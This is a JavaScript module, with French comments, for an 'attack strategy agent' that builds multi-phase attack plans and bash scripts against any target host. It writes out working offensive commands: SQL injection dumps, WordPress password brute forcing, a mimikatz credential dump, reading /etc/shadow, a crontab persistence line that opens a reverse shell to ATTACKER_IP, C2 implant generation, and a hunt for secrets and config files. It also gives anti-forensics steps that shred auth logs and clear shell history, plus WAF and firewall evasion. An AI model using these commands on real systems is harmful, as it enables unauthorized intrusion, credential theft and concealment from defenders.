/**
 * OMNI Attack Strategy Agent
 * Génère des scripts et stratégies d'attaque personnalisés
 * basés sur les résultats de reconnaissance et les findings
 */
'use strict';

const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

class AttackStrategyAgent {
  constructor(opts = {}) {
    this.outputDir = opts.outputDir || path.join(__dirname, '..', 'output', 'strategies');
    this.openRouterKey = opts.openRouterKey || process.env.OPENROUTER_API_KEY || '';
    this.strategies = new Map();
    if (!fs.existsSync(this.outputDir)) fs.mkdirSync(this.outputDir, { recursive: true });
  }

  // ── Génération de stratégie basée sur le profil cible ──────────────────
  generateStrategy(target, profile = {}) {
    const id = crypto.randomUUID();
    const timestamp = Date.now();
    const {
      ports = [], services = [], cms = null, waf = null,
      os = 'unknown', cloudProvider = null, findings = [],
      techStack = [], vulns = []
    } = profile;

    const phases = this._buildAttackPhases(target, profile);
    const scripts = this._generateScripts(target, profile, phases);
    const chainOfAttack = this._buildChainOfAttack(phases, findings);
    const tools = this._recommendTools(profile);
    const opsec = this._generateOpsecPlan(profile);

    const strategy = {
      id, target, timestamp,
      profile: { ports, services, cms, waf, os, cloudProvider, techStack },
      phases, scripts, chainOfAttack, tools, opsec,
      priority: this._calculatePriority(findings, vulns),
      estimatedTime: this._estimateTime(phases),
      difficulty: this._assessDifficulty(profile),
      summary: this._generateSummary(target, phases, findings)
    };

    this.strategies.set(id, strategy);
    this._saveStrategy(id, strategy);
    return strategy;
  }

  // ── Construction des phases d'attaque ─────────────────────────────────
  _buildAttackPhases(target, profile) {
    const phases = [];
    const { ports = [], services = [], cms, waf, cloudProvider, findings = [] } = profile;

    // Phase 1: Reconnaissance
    phases.push({
      phase: 1,
      name: 'Reconnaissance & Information Gathering',
      icon: '🔍',
      status: 'pending',
      priority: 'critical',
      steps: [
        { tool: 'nmap', cmd: `nmap -sV -sC -O -p- --min-rate 5000 -T4 ${target}`, desc: 'Full port scan + service detection + OS fingerprint' },
        { tool: 'subfinder', cmd: `subfinder -d ${target} -all -recursive -o /tmp/subs_${target}.txt`, desc: 'Subdomain enumeration' },
        { tool: 'httpx', cmd: `httpx -l /tmp/subs_${target}.txt -title -tech-detect -status-code -json -o /tmp/httpx_${target}.json`, desc: 'HTTP probing + tech detection' },
        { tool: 'whatweb', cmd: `whatweb -a 3 ${target}`, desc: 'Web technology fingerprinting' },
        { tool: 'whois', cmd: `whois ${target}`, desc: 'WHOIS lookup' },
        { tool: 'dig', cmd: `dig ${target} ANY +noall +answer`, desc: 'DNS enumeration' },
        { tool: 'shodan', cmd: `shodan search hostname:${target}`, desc: 'Shodan passive recon' },
      ]
    });

    // Phase 2: Scanning
    phases.push({
      phase: 2,
      name: 'Vulnerability Scanning',
      icon: '🎯',
      status: 'pending',
      priority: 'high',
      steps: [
        { tool: 'nuclei', cmd: `nuclei -u https://${target} -severity critical,high,medium -o /tmp/nuclei_${target}.txt`, desc: 'Vulnerability templates scan' },
        { tool: 'nikto', cmd: `nikto -h ${target} -Tuning 1234578x -output /tmp/nikto_${target}.txt`, desc: 'Web server vulnerability scan' },
        ...(ports.includes(3306) ? [{ tool: 'nmap', cmd: `nmap -sV -p 3306 --script mysql-* ${target}`, desc: 'MySQL vulnerability check' }] : []),
        ...(ports.includes(22) ? [{ tool: 'nmap', cmd: `nmap -p 22 --script ssh-* ${target}`, desc: 'SSH vulnerability check' }] : []),
        ...(ports.includes(443) || ports.includes(80) ? [
          { tool: 'sqlmap', cmd: `sqlmap -u https://${target}/ --crawl=2 --forms --level=3 --risk=2 --batch --output-dir=/tmp/sqlmap_${target}`, desc: 'SQL injection scan' },
          { tool: 'xsstrike', cmd: `python3 XSStrike.py -u https://${target}/ --crawl --blind`, desc: 'XSS vulnerability scan' },
        ] : []),
      ]
    });

    // Phase 3: Exploitation
    const exploitSteps = [];
    if (findings.some(f => f.type === 'sqli')) {
      exploitSteps.push({ tool: 'sqlmap', cmd: `sqlmap -u "${findings.find(f=>f.type==='sqli')?.url||`https://${target}`}" --dump --batch --threads=10`, desc: 'SQL injection exploitation + dump' });
    }
    if (cms === 'wordpress') {
      exploitSteps.push({ tool: 'wpscan', cmd: `wpscan --url https://${target} --enumerate u,vp,ap --api-token $WPSCAN_TOKEN`, desc: 'WordPress deep scan' });
      exploitSteps.push({ tool: 'wpscan', cmd: `wpscan --url https://${target} --password-attack xmlrpc -P /home/mass/pentest/wordlists/rockyou.txt`, desc: 'WordPress brute force via XML-RPC' });
    }
    if (cms === 'joomla') {
      exploitSteps.push({ tool: 'joomscan', cmd: `joomscan --url https://${target}`, desc: 'Joomla vulnerability scan' });
    }
    if (cloudProvider === 'aws') {
      exploitSteps.push({ tool: 'prowler', cmd: `prowler aws --output json`, desc: 'AWS security audit' });
      exploitSteps.push({ tool: 's3enum', cmd: `s3enum -s ${target} -wordlist /tmp/buckets.txt`, desc: 'S3 bucket enumeration' });
    }
    if (exploitSteps.length === 0) {
      exploitSteps.push({ tool: 'metasploit', cmd: `msfconsole -q -x "use scanner/portscan/tcp; set RHOSTS ${target}; run; exit"`, desc: 'Metasploit generic exploit search' });
      exploitSteps.push({ tool: 'searchsploit', cmd: `searchsploit ${services.join(' ')}`, desc: 'SearchSploit vulnerability lookup' });
    }
    phases.push({ phase: 3, name: 'Exploitation', icon: '💥', status: 'pending', priority: 'high', steps: exploitSteps });

    // Phase 4: Post-Exploitation
    phases.push({
      phase: 4,
      name: 'Post-Exploitation & Lateral Movement',
      icon: '🦠',
      status: 'pending',
      priority: 'medium',
      steps: [
        { tool: 'linpeas', cmd: `curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh`, desc: 'Linux privilege escalation check' },
        { tool: 'mimikatz', cmd: `mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"`, desc: 'Windows credential dump (if Windows target)' },
        { tool: 'nmap', cmd: `nmap -sn ${target.split('.').slice(0,3).join('.')}.0/24`, desc: 'Internal network discovery' },
        { tool: 'custom', cmd: `cat /etc/passwd; cat /etc/shadow; ls /root; crontab -l`, desc: 'Sensitive file collection' },
      ]
    });

    // Phase 5: Exfiltration & Persistence
    phases.push({
      phase: 5,
      name: 'Data Exfiltration & Persistence',
      icon: '📤',
      status: 'pending',
      priority: 'medium',
      steps: [
        { tool: 'trufflehog', cmd: `trufflehog filesystem /var/www/ --json`, desc: 'Search for secrets in web root' },
        { tool: 'custom', cmd: `find / -name "*.env" -o -name "config.php" -o -name "wp-config.php" 2>/dev/null | head -20`, desc: 'Config file discovery' },
        { tool: 'sliver', cmd: `sliver-client generate --os linux --arch 64 --name omni_agent`, desc: 'Generate C2 implant' },
        { tool: 'crontab', cmd: `(crontab -l 2>/dev/null; echo "@reboot nc -e /bin/sh ATTACKER_IP 4444 &") | crontab -`, desc: 'Establish persistence via crontab' },
      ]
    });

    // Phase 6: Reporting
    phases.push({
      phase: 6,
      name: 'Reporting & Evidence Collection',
      icon: '📊',
      status: 'pending',
      priority: 'low',
      steps: [
        { tool: 'gowitness', cmd: `gowitness scan file -f /tmp/subs_${target}.txt --threads 4`, desc: 'Screenshot all discovered URLs' },
        { tool: 'custom', cmd: `zip -r /tmp/omni_loot_${target}.zip /tmp/*${target}*`, desc: 'Package all findings for report' },
      ]
    });

    return phases;
  }

  // ── Génération de scripts bash exécutables ────────────────────────────
  _generateScripts(target, profile, phases) {
    const scripts = {};
    const safeTarget = target.replace(/[^a-z0-9]/gi, '_');

    // Script de reconnaissance complet
    scripts.recon = {
      name: `recon_${safeTarget}.sh`,
      description: 'Script de reconnaissance complet',
      content: `#!/bin/bash
# OMNI Attack Strategy — Reconnaissance Script
# Target: ${target}
# Generated: ${new Date().toISOString()}
# ============================================================
set -euo pipefail
TARGET="${target}"
OUTPUT_DIR="/tmp/omni_${safeTarget}"
mkdir -p "$OUTPUT_DIR"
echo "[*] Starting reconnaissance on $TARGET"

# DNS & WHOIS
echo "[+] DNS Enumeration"
dig $TARGET ANY +noall +answer > "$OUTPUT_DIR/dns.txt" 2>&1
whois $TARGET > "$OUTPUT_DIR/whois.txt" 2>&1

# Port Scanning
echo "[+] Port Scanning (Fast)"
nmap -sV -sC -O --min-rate 5000 -T4 $TARGET -oA "$OUTPUT_DIR/nmap_fast" 2>&1

# Full port scan in background
echo "[+] Full Port Scan (background)"
nmap -p- --min-rate 10000 -T4 $TARGET -oA "$OUTPUT_DIR/nmap_full" &

# Subdomain Enumeration
echo "[+] Subdomain Enumeration"
subfinder -d $TARGET -all -recursive -o "$OUTPUT_DIR/subdomains.txt" 2>&1 || true
amass enum -passive -d $TARGET -o "$OUTPUT_DIR/amass.txt" 2>&1 || true
sort -u "$OUTPUT_DIR/subdomains.txt" "$OUTPUT_DIR/amass.txt" > "$OUTPUT_DIR/all_subs.txt" 2>/dev/null || true

# HTTP Probing
echo "[+] HTTP Probing"
httpx -l "$OUTPUT_DIR/all_subs.txt" -title -tech-detect -status-code -json -o "$OUTPUT_DIR/httpx.json" 2>&1 || true

# Web Tech
echo "[+] Web Technology Detection"
whatweb -a 3 https://$TARGET > "$OUTPUT_DIR/whatweb.txt" 2>&1 || true

echo "[✓] Reconnaissance complete. Results in $OUTPUT_DIR"
wait
`
    };

    // Script de scan de vulnérabilités
    scripts.vuln_scan = {
      name: `vuln_scan_${safeTarget}.sh`,
      description: 'Scan de vulnérabilités automatisé',
      content: `#!/bin/bash
# OMNI Attack Strategy — Vulnerability Scan Script
# Target: ${target}
TARGET="${target}"
OUTPUT_DIR="/tmp/omni_${safeTarget}"
mkdir -p "$OUTPUT_DIR"
echo "[*] Starting vulnerability scan on $TARGET"

# Nuclei
echo "[+] Running Nuclei templates"
nuclei -u https://$TARGET -severity critical,high,medium -o "$OUTPUT_DIR/nuclei.txt" 2>&1 || true

# Nikto
echo "[+] Running Nikto"
nikto -h $TARGET -Tuning 1234578x -output "$OUTPUT_DIR/nikto.txt" 2>&1 || true

# SQLMap
echo "[+] SQLMap testing"
sqlmap -u "https://$TARGET/" --crawl=2 --forms --level=3 --risk=2 --batch --output-dir="$OUTPUT_DIR/sqlmap" 2>&1 || true

# Directory Fuzzing
echo "[+] Directory fuzzing"
ffuf -u "https://$TARGET/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -o "$OUTPUT_DIR/ffuf.json" -of json -mc 200,301,302 -t 100 2>&1 || true

echo "[✓] Vulnerability scan complete"
`
    };

    // Script d'exploitation
    scripts.exploit = {
      name: `exploit_${safeTarget}.sh`,
      description: 'Script d\'exploitation automatisé',
      content: `#!/bin/bash
# OMNI Attack Strategy — Exploitation Script
# Target: ${target}
# ⚠️  USE WITH EXPLICIT AUTHORIZATION ONLY
TARGET="${target}"
OUTPUT_DIR="/tmp/omni_${safeTarget}/exploit"
mkdir -p "$OUTPUT_DIR"
echo "[*] Starting exploitation phase on $TARGET"

# Check for common web vulns
echo "[+] Testing for LFI/RFI"
for param in "file" "page" "include" "path" "load"; do
  curl -sk "https://$TARGET/?$param=../../etc/passwd" | grep -q "root:" && echo "[!] LFI FOUND: ?$param=../../etc/passwd" || true
done

# SSRF Check
echo "[+] Testing for SSRF"
curl -sk "https://$TARGET/?url=http://169.254.169.254/latest/meta-data/" | grep -q "ami-id" && echo "[!] AWS SSRF found!" || true

# Open Redirect
echo "[+] Testing for Open Redirect"
curl -sk -L "https://$TARGET/redirect?url=https://evil.com" | grep -q "evil.com" && echo "[!] Open redirect found!" || true

echo "[✓] Exploitation checks complete. Check $OUTPUT_DIR"
`
    };

    // Script post-exploitation
    scripts.post_exploit = {
      name: `post_exploit_${safeTarget}.sh`,
      description: 'Post-exploitation et persistance',
      content: `#!/bin/bash
# OMNI Attack Strategy — Post-Exploitation Script
# ⚠️  USE WITH EXPLICIT AUTHORIZATION ONLY
echo "[*] Post-exploitation phase"

# System info
uname -a; id; whoami; ip addr; cat /etc/passwd | head -20

# Search sensitive files
find / -name "*.env" -o -name "config.php" -o -name "*.pem" -o -name "*.key" 2>/dev/null | head -30

# Database credentials
find / -name "wp-config.php" -o -name "config.yml" -o -name "database.yml" 2>/dev/null | xargs grep -l "password" 2>/dev/null | head -10

# Network discovery
ip route; arp -n; netstat -tulpn 2>/dev/null

echo "[✓] Post-exploitation complete"
`
    };

    return scripts;
  }

  // ── Chaîne d'attaque intelligente ────────────────────────────────────
  _buildChainOfAttack(phases, findings) {
    const chain = [];
    
    // Prioritize based on findings
    if (findings.some(f => f.severity === 'critical')) {
      chain.push({ step: 1, action: 'Exploit critical vulnerability immediately', priority: 'CRITICAL', automated: true });
    }
    
    phases.forEach((phase, idx) => {
      chain.push({
        step: idx + 1,
        phase: phase.name,
        icon: phase.icon,
        conditions: idx === 0 ? 'Always execute' : `After Phase ${idx} completes`,
        automated: idx < 2,
        parallelizable: idx === 1
      });
    });

    return chain;
  }

  // ── Recommandation d'outils ───────────────────────────────────────────
  _recommendTools(profile) {
    const tools = [
      { name: 'nmap', category: 'recon', priority: 1, installed: true, desc: 'Network scanner' },
      { name: 'nuclei', category: 'vuln', priority: 1, desc: 'Template-based scanner' },
      { name: 'sqlmap', category: 'exploit', priority: 2, desc: 'SQL injection tool' },
      { name: 'subfinder', category: 'recon', priority: 1, desc: 'Subdomain finder' },
      { name: 'httpx', category: 'recon', priority: 1, desc: 'HTTP prober' },
      { name: 'ffuf', category: 'fuzz', priority: 2, desc: 'Web fuzzer' },
      { name: 'hydra', category: 'brute', priority: 2, desc: 'Password brute forcer' },
      { name: 'john', category: 'crack', priority: 2, desc: 'Hash cracker' },
      { name: 'metasploit', category: 'exploit', priority: 3, desc: 'Exploit framework' },
      { name: 'burpsuite', category: 'proxy', priority: 2, desc: 'Web proxy & scanner' },
      { name: 'nikto', category: 'vuln', priority: 2, desc: 'Web server scanner' },
      { name: 'whatweb', category: 'recon', priority: 1, desc: 'Web tech fingerprinter' },
      { name: 'trufflehog', category: 'secrets', priority: 2, desc: 'Secrets scanner' },
    ];

    if (profile.cloudProvider === 'aws') {
      tools.push({ name: 'prowler', category: 'cloud', priority: 1, desc: 'AWS security auditor' });
      tools.push({ name: 'pacu', category: 'cloud', priority: 2, desc: 'AWS exploitation framework' });
      tools.push({ name: 'aws-cli', category: 'cloud', priority: 1, desc: 'AWS command line' });
    }

    if (profile.cms === 'wordpress') {
      tools.push({ name: 'wpscan', category: 'cms', priority: 1, desc: 'WordPress scanner' });
    }

    return tools.sort((a, b) => a.priority - b.priority);
  }

  // ── Plan OPSEC ────────────────────────────────────────────────────────
  _generateOpsecPlan(profile) {
    return {
      proxyChain: ['VPN', 'TOR', 'ProxChains'],
      userAgentRotation: true,
      timingObfuscation: { minDelay: 1000, maxDelay: 5000 },
      logCleaning: ['bash_history', 'auth.log', 'syslog'],
      techniques: [
        'Rotate IPs every 30 requests',
        'Use legitimate user agents from browser UA lists',
        'Throttle requests to avoid WAF detection',
        profile.waf ? `Bypass ${profile.waf} WAF with encoding techniques` : 'Monitor for rate limiting',
        'Clear /tmp files after exfiltration',
        'Use encrypted channels (HTTPS) for C2 communication',
      ],
      antiForensics: [
        'shred -vfz /var/log/auth.log',
        'history -c && unset HISTFILE',
        'rm -rf /tmp/omni_* 2>/dev/null',
      ]
    };
  }

  // ── Utilitaires ───────────────────────────────────────────────────────
  _calculatePriority(findings, vulns) {
    const criticals = findings.filter(f => f.severity === 'critical').length;
    const highs = findings.filter(f => f.severity === 'high').length;
    if (criticals > 0) return 'P1-CRITICAL';
    if (highs > 2) return 'P2-HIGH';
    if (highs > 0) return 'P3-MEDIUM';
    return 'P4-LOW';
  }

  _estimateTime(phases) {
    const times = { 1: '30-60 min', 2: '1-2 hours', 3: '2-4 hours', 4: '1-3 hours', 5: '30-60 min', 6: '30 min' };
    const total = phases.length * 2;
    return `${total}-${total * 2} hours total`;
  }

  _assessDifficulty(profile) {
    let score = 0;
    if (profile.waf) score += 2;
    if (profile.cloudProvider) score += 1;
    if (profile.ports?.length > 20) score -= 1;
    if (score >= 3) return 'Hard';
    if (score >= 1) return 'Medium';
    return 'Easy';
  }

  _generateSummary(target, phases, findings) {
    return `Attack strategy for ${target}: ${phases.length} phases planned. ` +
      `${findings.length} initial findings detected. ` +
      `Priority: ${this._calculatePriority(findings, [])}. ` +
      `Estimated completion: ${this._estimateTime(phases)}.`;
  }

  _saveStrategy(id, strategy) {
    const file = path.join(this.outputDir, `strategy_${id}.json`);
    fs.writeFileSync(file, JSON.stringify(strategy, null, 2));
    return file;
  }

  // ── API Methods ───────────────────────────────────────────────────────
  getStrategy(id) { return this.strategies.get(id) || null; }

  listStrategies() {
    const files = fs.readdirSync(this.outputDir).filter(f => f.endsWith('.json'));
    return files.map(f => {
      try {
        const data = JSON.parse(fs.readFileSync(path.join(this.outputDir, f), 'utf8'));
        return { id: data.id, target: data.target, timestamp: data.timestamp, priority: data.priority, difficulty: data.difficulty, phases: data.phases?.length };
      } catch { return null; }
    }).filter(Boolean).sort((a, b) => b.timestamp - a.timestamp);
  }

  generateNmapStrategy(target, scanType = 'comprehensive') {
    const strategies = {
      quick: {
        name: 'Quick Scan',
        cmd: `nmap -T4 -F ${target}`,
        desc: 'Fast scan of 100 most common ports'
      },
      comprehensive: {
        name: 'Comprehensive Scan',
        cmd: `nmap -sV -sC -O -p- --min-rate 5000 -T4 --open ${target}`,
        desc: 'Full port scan with service/OS detection'
      },
      stealth: {
        name: 'Stealth SYN Scan',
        cmd: `nmap -sS -T2 -f --randomize-hosts --data-length 15 ${target}`,
        desc: 'Stealth SYN scan with fragmentation'
      },
      aggressive: {
        name: 'Aggressive Scan',
        cmd: `nmap -A -T5 -p- ${target}`,
        desc: 'Aggressive: OS, services, scripts, traceroute'
      },
      udp: {
        name: 'UDP Scan',
        cmd: `nmap -sU -T4 --top-ports 200 ${target}`,
        desc: 'UDP port scan (top 200)'
      },
      vuln: {
        name: 'Vulnerability Scan',
        cmd: `nmap -sV --script=vuln ${target}`,
        desc: 'Run all vulnerability scripts'
      },
      smb: {
        name: 'SMB Scan',
        cmd: `nmap -p 445 --script smb-vuln-* ${target}`,
        desc: 'SMB vulnerability check (EternalBlue, etc.)'
      },
      web: {
        name: 'Web Scan',
        cmd: `nmap -sV -p 80,443,8080,8443,3000,5000 --script=http-* ${target}`,
        desc: 'Web services enumeration'
      },
      firewall: {
        name: 'Firewall Bypass',
        cmd: `nmap -f -D RND:10 -sS --source-port 53 ${target}`,
        desc: 'Firewall evasion techniques'
      }
    };
    return strategies[scanType] || strategies.comprehensive;
  }
}

module.exports = AttackStrategyAgent;
